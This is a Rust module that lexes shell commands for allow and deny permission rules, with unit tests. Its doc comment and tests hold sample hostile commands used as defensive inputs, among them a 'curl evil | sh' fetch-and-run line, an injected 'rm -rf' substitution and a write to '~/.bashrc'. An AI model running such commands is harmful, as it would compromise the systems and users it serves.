//! Just enough POSIX shell lexing for permission decisions.
//!
//! Two questions are asked of a command string:
//!
//! * Is it *simple*: a single command whose words are fully determined by the text, with no
//!   unquoted control or substitution syntax? Only simple commands may be matched by an
//!   allow rule, because a glob over the raw string cannot tell `cargo build` from
//!   `cargo build; curl evil | sh`.
//! * What are its *segments*: the commands it would run, split on `;`, `&&`, `||`, `|`, `&`,
//!   newlines, `(`, `)`, backticks and `$(`? Deny rules and the hard-deny list are applied
//!   to every segment, including the script inside `sh -c '...'` and `eval`, the command a
//!   wrapper (`sudo`, `env`, `timeout`, `xargs` ...) or `find -exec` runs, and the program
//!   reduced to its basename.
//!
//! This is a conservative lexer, not a shell parser. Whatever it cannot make sense of
//! (an unterminated quote, a trailing backslash) is reported as a parse failure and callers
//! fall back to matching the whole string.

use std::collections::HashSet;

/// Nested `sh -c` / `eval` scripts are examined to this depth.
const MAX_NESTING: usize = 4;
/// Words that run the following command and so are skipped when looking for the program.
/// Their own flags and arguments are skipped with them, see [`WRAPPER_ARG_FLAGS`].
const WRAPPERS: &[&str] = &[
    "sudo", "doas", "env", "command", "exec", "nohup", "time", "nice", "builtin", "setsid",
    "stdbuf", "timeout", "busybox", "xargs", "watch", "ionice", "{", "!", "then", "do", "else",
    "if", "while", "until",
];
/// For a wrapper: the options that take the next word as their argument, and how many plain
/// words (`timeout DURATION`) precede the wrapped command. Options with an attached
/// argument (`-n5`, `--user=x`) need no entry.
const WRAPPER_ARG_FLAGS: &[(&str, &[&str], usize)] = &[
    ("env", &["-u", "--unset", "-C", "--chdir"], 0),
    (
        "sudo",
        &[
            "-u",
            "-g",
            "-C",
            "-D",
            "-h",
            "-p",
            "-R",
            "-r",
            "-t",
            "-T",
            "-U",
            "--user",
            "--group",
            "--host",
            "--prompt",
            "--chdir",
            "--role",
            "--type",
            "--other-user",
            "--close-from",
            "--chroot",
        ],
        0,
    ),
    ("doas", &["-u", "-C"], 0),
    ("nice", &["-n", "--adjustment"], 0),
    ("timeout", &["-s", "-k", "--signal", "--kill-after"], 1),
    (
        "stdbuf",
        &["-i", "-o", "-e", "--input", "--output", "--error"],
        0,
    ),
    ("time", &["-f", "-o", "--format", "--output"], 0),
    ("exec", &["-a"], 0),
    ("watch", &["-n", "--interval"], 0),
    (
        "ionice",
        &["-c", "-n", "-p", "-P", "-u", "--class", "--classdata"],
        0,
    ),
    (
        "xargs",
        &[
            "-I",
            "-n",
            "-P",
            "-d",
            "-E",
            "-L",
            "-s",
            "-a",
            "--arg-file",
            "--max-args",
            "--max-procs",
            "--delimiter",
            "--max-lines",
            "--max-chars",
            "--eof",
        ],
        0,
    ),
];
/// `find` options that run a command, ended by a `;` or `+` word.
const FIND_EXEC: &[&str] = &["-exec", "-execdir", "-ok", "-okdir"];
/// Stands in for the arguments `xargs` reads from stdin, so `rm *` also sees `xargs rm`.
const STDIN_ARGS: &str = "{}";
const SHELLS: &[&str] = &["sh", "bash", "zsh", "dash", "ksh", "ash"];

/// Raised when the command cannot be tokenized.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ParseError;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Parsed {
    /// Words of each command, quotes removed. Wrapper-stripped variants (`sudo rm x` also
    /// yields `rm x`) and the scripts of `sh -c` are included as extra entries.
    pub segments: Vec<Vec<String>>,
    /// Substitution syntax hides inside double quotes, which the segments cannot show.
    /// Callers should also try the whole string.
    pub fuzzy: bool,
}

struct Scan {
    segments: Vec<String>,
    simple: bool,
    fuzzy: bool,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Quote {
    None,
    Single,
    Double,
}

fn single_quoted(text: &str) -> String {
    format!("'{}'", text.replace('\'', "'\\''"))
}

/// Up to `max` digits of `radix` from `chars`, as a character (invalid values give `None`).
fn numeric_escape(
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
    radix: u32,
    max: usize,
) -> Option<char> {
    let mut value = 0u32;
    let mut taken = 0;
    while taken < max
        && let Some(d) = chars.peek().and_then(|c| c.to_digit(radix))
    {
        value = value * radix + d;
        chars.next();
        taken += 1;
    }
    (taken > 0).then_some(value).and_then(char::from_u32)
}

/// The text of a `$'...'` string whose opening quote was consumed, escapes decoded. Like
/// bash, a NUL ends the value. Errors when the closing quote is missing.
fn ansi_c_string(
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
) -> Result<String, ParseError> {
    let mut out = String::new();
    let mut ended = false; // after a NUL
    loop {
        let c = chars.next().ok_or(ParseError)?;
        let decoded = match c {
            '\'' => return Ok(out),
            '\\' => {
                let e = chars.next().ok_or(ParseError)?;
                match e {
                    'n' => Some('\n'),
                    't' => Some('\t'),
                    'r' => Some('\r'),
                    'a' => Some('\x07'),
                    'b' => Some('\x08'),
                    'f' => Some('\x0c'),
                    'v' => Some('\x0b'),
                    'e' | 'E' => Some('\x1b'),
                    '\\' | '\'' | '"' | '?' => Some(e),
                    'x' => numeric_escape(chars, 16, 2).or_else(|| {
                        out.push('\\');
                        Some('x')
                    }),
                    'u' => numeric_escape(chars, 16, 4),
                    'U' => numeric_escape(chars, 16, 8),
                    '0'..='7' => {
                        // the digit already read is the first of up to three
                        let mut v = e.to_digit(8).unwrap_or(0);
                        for _ in 0..2 {
                            match chars.peek().and_then(|c| c.to_digit(8)) {
                                Some(d) => {
                                    v = v * 8 + d;
                                    chars.next();
                                }
                                None => break,
                            }
                        }
                        char::from_u32(v & 0xff)
                    }
                    'c' => chars.next().map(|k| char::from((k as u32 & 0x1f) as u8)),
                    other => {
                        out.push('\\');
                        Some(other)
                    }
                }
            }
            other => Some(other),
        };
        match decoded {
            Some('\0') => ended = true,
            Some(d) if !ended => out.push(d),
            _ => {}
        }
    }
}

fn scan(cmd: &str) -> Result<Scan, ParseError> {
    let mut segments = vec![String::new()];
    let (mut simple, mut fuzzy) = (true, false);
    let mut quote = Quote::None;
    let mut chars = cmd.chars().peekable();
    let cut = |segments: &mut Vec<String>| {
        if segments.last().is_some_and(|s| !s.is_empty()) {
            segments.push(String::new());
        }
    };
    while let Some(c) = chars.next() {
        let cur = segments.last_mut().expect("never empty");
        match (quote, c) {
            (Quote::Single, '\'') => {
                cur.push(c);
                quote = Quote::None;
            }
            (Quote::Single, _) => cur.push(c),
            (Quote::Double, '"') => {
                cur.push(c);
                quote = Quote::None;
            }
            (Quote::Double, '\\') => {
                cur.push(c);
                cur.push(chars.next().ok_or(ParseError)?);
            }
            (Quote::Double, '$' | '`') => {
                // Variable and command substitution are live inside double quotes.
                simple = false;
                fuzzy = true;
                cur.push(c);
            }
            (Quote::Double, _) => cur.push(c),
            (Quote::None, '\'') => {
                cur.push(c);
                quote = Quote::Single;
            }
            (Quote::None, '"') => {
                cur.push(c);
                quote = Quote::Double;
            }
            (Quote::None, '\\') => {
                let next = chars.next().ok_or(ParseError)?;
                if next == '\n' {
                    simple = false; // line continuation
                }
                cur.push(c);
                cur.push(next);
            }
            (Quote::None, ';' | '|' | '&' | '\n' | '(' | ')' | '`') => {
                simple = false;
                cut(&mut segments);
            }
            (Quote::None, '<' | '>') => {
                simple = false;
                cur.push(c);
            }
            (Quote::None, '$') => match chars.peek() {
                // `$'...'` has backslash escapes and its own idea of where it ends; its
                // value is fully known, so it is decoded into a plain single-quoted word.
                Some('\'') => {
                    chars.next();
                    cur.push_str(&single_quoted(&ansi_c_string(&mut chars)?));
                }
                // `$"..."` is a double-quoted string (locale lookup aside).
                Some('"') => {
                    chars.next();
                    cur.push('"');
                    quote = Quote::Double;
                }
                Some('(') => {
                    simple = false;
                    chars.next();
                    cut(&mut segments);
                }
                _ => {
                    simple = false;
                    cur.push(c);
                }
            },
            (Quote::None, _) => cur.push(c),
        }
    }
    if quote != Quote::None {
        return Err(ParseError);
    }
    segments.retain(|s| !s.trim().is_empty());
    Ok(Scan {
        segments,
        simple,
        fuzzy,
    })
}

fn is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        !name.is_empty()
            && !name.starts_with(|c: char| c.is_ascii_digit())
            && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

/// The last path component of a program word: `/bin/rm` and `./rm` are `rm`.
fn basename(word: &str) -> &str {
    match word.rsplit('/').next() {
        Some(base) if !base.is_empty() => base,
        _ => word,
    }
}

/// What follows a wrapper: how many of `rest` belong to the wrapper itself (its options,
/// their arguments, `timeout`'s duration), and words an `env -S STRING` splits into.
fn wrapper_skip(wrapper: &str, rest: &[String]) -> (usize, Vec<String>) {
    let (arg_flags, mut plain) = WRAPPER_ARG_FLAGS
        .iter()
        .find(|(name, ..)| *name == wrapper)
        .map_or((&[][..], 0), |(_, flags, plain)| (*flags, *plain));
    let mut i = 0;
    while let Some(w) = rest.get(i) {
        if w == "--" {
            i += 1;
            break;
        }
        if wrapper == "env" && (w == "-S" || w == "--split-string") {
            let split = rest
                .get(i + 1)
                .and_then(|s| shlex::split(s))
                .unwrap_or_default();
            return (i + 2, split);
        }
        if w.starts_with('-') && w.len() > 1 {
            i += 1 + usize::from(arg_flags.contains(&w.as_str()));
        } else if wrapper == "env" && is_assignment(w) {
            i += 1;
        } else if plain > 0 {
            plain -= 1;
            i += 1;
        } else {
            break;
        }
    }
    (i.min(rest.len()), Vec::new())
}

/// The command `words` ultimately runs: leading `VAR=x`, wrappers (with their options and
/// arguments) removed and the program reduced to its basename. The flag is true when the
/// arguments come from stdin (`xargs`).
fn strip_wrappers(words: &[String]) -> (Vec<String>, bool) {
    let mut w = words.to_vec();
    let mut stdin_args = false;
    // each pass removes at least one word, so this ends
    loop {
        let assignments = w.iter().take_while(|x| is_assignment(x)).count();
        w.drain(..assignments);
        let Some(first) = w.first() else {
            return (w, stdin_args);
        };
        let program = basename(first).to_string();
        if !WRAPPERS.contains(&program.as_str()) {
            w[0] = program;
            return (w, stdin_args);
        }
        stdin_args |= program == "xargs";
        let (skip, spliced) = wrapper_skip(&program, &w[1..]);
        w.drain(..1 + skip);
        w.splice(0..0, spliced);
    }
}

/// Commands that `find -exec CMD ... ;` (and `-execdir`, `-ok`) would run.
fn find_commands(words: &[String]) -> Vec<Vec<String>> {
    if words.first().map(String::as_str) != Some("find") {
        return Vec::new();
    }
    let mut found = Vec::new();
    let mut i = 1;
    while i < words.len() {
        if FIND_EXEC.contains(&words[i].as_str()) {
            let rest = &words[i + 1..];
            let end = rest
                .iter()
                .position(|w| w == ";" || w == "+")
                .unwrap_or(rest.len());
            if end > 0 {
                found.push(rest[..end].to_vec());
            }
            i += end + 1;
        }
        i += 1;
    }
    found
}

/// The script run by `sh -c SCRIPT` or `eval ARGS...`.
fn inner_script(words: &[String]) -> Option<String> {
    let prog = words.first()?.rsplit('/').next()?;
    if prog == "eval" {
        return (words.len() > 1).then(|| words[1..].join(" "));
    }
    if !SHELLS.contains(&prog) {
        return None;
    }
    let at = words
        .iter()
        .skip(1)
        .position(|w| w.starts_with('-') && !w.starts_with("--") && w[1..].contains('c'))?;
    words.get(at + 2).cloned()
}

/// Add the commands behind one command word list: itself, what is left once wrappers are
/// stripped, the script of `sh -c` and `eval`, and the commands `find -exec` runs.
fn expand(
    words: Vec<String>,
    depth: usize,
    out: &mut Vec<Vec<String>>,
    fuzzy: &mut bool,
) -> Result<(), ParseError> {
    let (stripped, stdin_args) = strip_wrappers(&words);
    if depth < MAX_NESTING {
        if let Some(script) = inner_script(&stripped) {
            collect(&script, depth + 1, out, fuzzy)?;
        }
        for nested in find_commands(&stripped) {
            expand(nested, depth + 1, out, fuzzy)?;
        }
    }
    if let Some(plain) = strip_git_globals(&stripped) {
        expand(plain, depth + 1, out, fuzzy)?;
    }
    if !stripped.is_empty() {
        if stdin_args {
            let mut with_args = stripped.clone();
            with_args.push(STDIN_ARGS.to_string());
            out.push(with_args);
        }
        if stripped != words {
            out.push(stripped);
        }
    }
    out.push(words);
    Ok(())
}

fn collect(
    cmd: &str,
    depth: usize,
    out: &mut Vec<Vec<String>>,
    fuzzy: &mut bool,
) -> Result<(), ParseError> {
    let scan = scan(cmd)?;
    *fuzzy |= scan.fuzzy;
    for seg in &scan.segments {
        let words = shlex::split(seg).ok_or(ParseError)?;
        if !words.is_empty() {
            expand(words, depth, out, fuzzy)?;
        }
    }
    Ok(())
}

/// Split `cmd` into the commands it would run (see the module docs).
pub fn parse(cmd: &str) -> Result<Parsed, ParseError> {
    let mut segments = Vec::new();
    let mut fuzzy = false;
    collect(cmd, 0, &mut segments, &mut fuzzy)?;
    let mut seen = HashSet::new();
    segments.retain(|s| seen.insert(s.clone()));
    Ok(Parsed { segments, fuzzy })
}

/// Characters after which a command may start inside a line.
const BOUNDARY: &str = ";&|()`'\"${";

fn is_boundary(prev: Option<char>) -> bool {
    prev.is_none_or(|c| c.is_whitespace() || BOUNDARY.contains(c))
}

/// Byte offsets in `cmd` where a command could start: the start of the line, or just after
/// whitespace or one of `; & | ( ) ` ' " $ {`, and not inside a quoted string. When the
/// quoting cannot be followed (an unterminated quote) quoted text counts as well, since
/// the lexer is then not to be trusted (`include_quoted` asks for the same on purpose,
/// for lines with a substitution inside double quotes). Used for the whole-line fallback of deny rules:
/// a pattern found mid-word (`terraform` for `rm *`) or inside a quoted argument
/// (`git commit -m 'git push'`) is not a command.
pub fn command_starts(cmd: &str, include_quoted: bool) -> Vec<usize> {
    let mut quoted_ok = Vec::new();
    let mut all = Vec::new();
    let (mut quote, mut ansi, mut ok) = (Quote::None, false, true);
    let mut prev: Option<char> = None;
    let mut chars = cmd.char_indices().peekable();
    while let Some((i, c)) = chars.next() {
        if is_boundary(prev) {
            all.push(i);
            if quote == Quote::None {
                quoted_ok.push(i);
            }
        }
        match (quote, c) {
            (Quote::None, '\\') => {
                chars.next();
            }
            (Quote::None, '\'') => {
                quote = Quote::Single;
                ansi = prev == Some('$');
            }
            (Quote::None, '"') => quote = Quote::Double,
            (Quote::Single, '\\') if ansi => {
                chars.next();
            }
            (Quote::Single, '\'') | (Quote::Double, '"') => quote = Quote::None,
            (Quote::Double, '\\') => {
                chars.next();
            }
            _ => {}
        }
        prev = Some(c);
    }
    if quote != Quote::None {
        ok = false;
    }
    if ok && !include_quoted {
        quoted_ok
    } else {
        all
    }
}

/// Words of `git ...` without git's global options (`-C dir`, `-c k=v`, `--git-dir`, ...),
/// so that `git -C . push` reads as `git push`. `None` when there is nothing to strip.
/// Only for deny and ask matching; it must never widen an allow.
fn strip_git_globals(words: &[String]) -> Option<Vec<String>> {
    if words.first().map(String::as_str) != Some("git") {
        return None;
    }
    let mut i = 1;
    while let Some(w) = words.get(i) {
        let w = w.as_str();
        if matches!(w, "-C" | "-c" | "--git-dir" | "--work-tree" | "--namespace") {
            i += 2;
        } else if matches!(
            w,
            "-P" | "-p"
                | "--no-pager"
                | "--paginate"
                | "--no-replace-objects"
                | "--literal-pathspecs"
                | "--bare"
                | "--no-optional-locks"
        ) || ["--git-dir=", "--work-tree=", "--namespace="]
            .iter()
            .any(|p| w.starts_with(p))
        {
            i += 1;
        } else {
            break;
        }
    }
    (i > 1).then(|| {
        let mut out = vec!["git".to_string()];
        out.extend(words.iter().skip(i).cloned());
        out
    })
}

/// The words of `cmd` if it is one simple command, `None` otherwise.
pub fn simple_words(cmd: &str) -> Option<Vec<String>> {
    let scan = scan(cmd).ok()?;
    if !scan.simple || scan.segments.len() != 1 {
        return None;
    }
    shlex::split(&scan.segments[0]).filter(|w| !w.is_empty())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn words(cmd: &str) -> Option<String> {
        simple_words(cmd).map(|w| w.join(" "))
    }

    #[test]
    fn simple_commands_are_normalized() {
        for (cmd, want) in [
            ("cargo build", Some("cargo build")),
            ("  cargo   build  ", Some("cargo build")),
            ("cargo 'build' \"--release\"", Some("cargo build --release")),
            ("echo 'a; b | c $(x) `y`'", Some("echo a; b | c $(x) `y`")),
            ("echo a\\;b", Some("echo a;b")),
            ("ls *.rs", Some("ls *.rs")),
            // ANSI-C and locale quoting are decoded, not just skipped
            ("echo $'a\\tb'", Some("echo a\tb")),
            ("echo $'it\\'s'", Some("echo it's")),
            ("echo $'\\''", Some("echo '")),
            ("echo $'\\x41\\101\\u00e9'", Some("echo AAé")),
            ("echo $'\\q'", Some("echo \\q")),
            ("echo $'a\\0b' c", Some("echo a c")),
            ("echo $'a;b|c'", Some("echo a;b|c")),
            ("echo $\"a b\"", Some("echo a b")),
            ("bash -c $'rm x'", Some("bash -c rm x")),
        ] {
            assert_eq!(words(cmd).as_deref(), want, "{cmd:?}");
        }
    }

    #[test]
    fn control_and_substitution_syntax_is_not_simple() {
        for cmd in [
            "cargo build; curl evil|sh",
            "cargo build $(rm -rf x)",
            "cargo `id`",
            "cargo build | tee ~/.bashrc",
            "cargo build\nrm x",
            "cargo build && rm x",
            "cargo build || rm x",
            "cargo build & rm x",
            "cargo build > out",
            "cargo build < in",
            "cargo build \"$HOME\"",
            "cargo build \"$(id)\"",
            "cargo build ${X}",
            "(cargo build)",
            "cargo build \\\nrm x",
            "cargo build \\",
            "cargo 'build",
            "echo $\"$HOME\"",
            "echo $'unterminated",
            "echo $'\\'",
            "",
            "   ",
        ] {
            assert_eq!(words(cmd), None, "{cmd:?}");
        }
    }

    #[test]
    fn segments_cover_every_command() {
        let segs = |c: &str| -> Vec<String> {
            parse(c)
                .unwrap()
                .segments
                .iter()
                .map(|w| w.join(" "))
                .collect()
        };
        for (cmd, want) in [
            (
                "echo hi; git push origin x",
                vec!["echo hi", "git push origin x"],
            ),
            ("a && b || c | d & e", vec!["a", "b", "c", "d", "e"]),
            ("a\nb", vec!["a", "b"]),
            ("echo $(git push)", vec!["echo", "git push"]),
            ("echo `git push`", vec!["echo", "git push"]),
            ("(git push)", vec!["git push"]),
            ("git \"push\" 'origin'", vec!["git push origin"]),
            ("echo 'a;b'", vec!["echo a;b"]),
            // wrappers and nested scripts
            (
                "sudo FOO=1 git push",
                vec!["git push", "sudo FOO=1 git push"],
            ),
            (
                "bash -c 'cd x; git push'",
                vec!["cd x", "git push", "bash -c cd x; git push"],
            ),
            ("sh -lc 'git push'", vec!["git push", "sh -lc git push"]),
            ("eval git push", vec!["git push", "eval git push"]),
            // ANSI-C quotes cannot hide or fake a separator
            (
                "echo $'\\''; rm x; echo $'y'",
                vec!["echo '", "rm x", "echo y"],
            ),
            ("echo $'a;b'", vec!["echo a;b"]),
            // wrappers lose their options and arguments, programs lose their directory
            ("env -i -u A B=1 rm x", vec!["rm x", "env -i -u A B=1 rm x"]),
            (
                "sudo -u root /bin/rm x",
                vec!["rm x", "sudo -u root /bin/rm x"],
            ),
            (
                "timeout -s KILL 5 nice -n 3 rm x",
                vec!["rm x", "timeout -s KILL 5 nice -n 3 rm x"],
            ),
            ("stdbuf -oL -e0 rm x", vec!["rm x", "stdbuf -oL -e0 rm x"]),
            ("./rm x", vec!["rm x", "./rm x"]),
            ("env -S 'rm -f x'", vec!["rm -f x", "env -S rm -f x"]),
            ("xargs -n1 rm", vec!["rm", "rm {}", "xargs -n1 rm"]),
            (
                "find . -exec rm {} +",
                vec!["rm {}", "find . -exec rm {} +"],
            ),
            (
                "find . -execdir rm {} \\; -ok mv {} y ;",
                vec!["rm {}", "mv {} y", "find . -execdir rm {} ; -ok mv {} y"],
            ),
        ] {
            let mut got = segs(cmd);
            let mut want: Vec<String> = want.into_iter().map(String::from).collect();
            got.sort();
            want.sort();
            assert_eq!(got, want, "{cmd:?}");
        }
        assert!(parse("echo 'x").is_err());
        assert!(parse("echo x\\").is_err());
        assert!(parse("echo \"$(git push)\"").unwrap().fuzzy);
    }
}
